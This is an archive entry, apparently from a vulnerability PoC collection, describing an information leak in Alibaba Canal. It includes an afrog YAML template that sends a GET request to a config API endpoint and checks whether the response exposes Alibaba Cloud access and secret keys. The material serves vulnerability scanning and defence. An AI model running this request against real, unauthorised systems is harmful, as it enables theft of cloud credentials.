---
title: 'alibaba-canal-info-leak: Alibaba Canal Information Leak'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba Canal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/alibaba-canal-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/tfN5Shzryxwabjcpvy5nEgWQ4hypv7lKUJx_WiuazijkfyonVAulBN0-cs1ZOREyp0uVY9mu8umij6Ih4qCRs0vJ7Lvfkw
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/alibaba-canal-info-leak.yaml
- https://github.com/emadshanab/Custom-Nuclei-Templates-1/blob/main/alibaba-canal-info-leak.yaml
- https://github.com/profsug/CoffinCNt-Nuclei-Templates/blob/main/alibaba-canal-info-leak.yaml
- https://github.com/ping-0day/templates/blob/main/alibaba-canal-info-leak.yaml
- https://github.com/sobinge/nuclei-templates/blob/main/http/exposures/configs/alibaba-canal-info-leak.yaml
- https://cve.imfht.com/poc_detail/03764d71eb29cbb55d264119d59271cdfeca400a
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# alibaba-canal-info-leak: Alibaba Canal Information Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tfN5Shzryxwabjcpvy5nEgWQ4hypv7lKUJx_WiuazijkfyonVAulBN0-cs1ZOREyp0uVY9mu8umij6Ih4qCRs0vJ7Lvfkw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Canal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="Alibaba-Canal"

## PoC

```yaml
id: alibaba-canal-info-leak

info:
  name: Alibaba Canal Information Leak
  author: Aquilao
  severity: high
  verified: true
  description: |-
    app="Alibaba-Canal"
  tags: alibaba,canal,info-leak
  created: 2023/06/24

rules:
  r0:
    request:
      method: GET
      path: /api/v1/canal/config/1/1
      headers:
        Content-Type: application/json
    expression: response.status == 200 && response.content_type.icontains("application/json") && response.body.bcontains(b"ncanal.aliyun.accessKey") && response.body.bcontains(b"ncanal.aliyun.secretKey")
expression: r0()
```

独立文件：[`pocs/2025/2025_alibaba-canal-info-leak-alibaba-canal-information-leak.yaml`](../../pocs/2025/2025_alibaba-canal-info-leak-alibaba-canal-information-leak.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/alibaba-canal-info-leak.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/alibaba-canal-info-leak.yaml
- https://github.com/emadshanab/Custom-Nuclei-Templates-1/blob/main/alibaba-canal-info-leak.yaml
- https://github.com/profsug/CoffinCNt-Nuclei-Templates/blob/main/alibaba-canal-info-leak.yaml
- https://github.com/ping-0day/templates/blob/main/alibaba-canal-info-leak.yaml
- https://github.com/sobinge/nuclei-templates/blob/main/http/exposures/configs/alibaba-canal-info-leak.yaml
- https://cve.imfht.com/poc_detail/03764d71eb29cbb55d264119d59271cdfeca400a
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
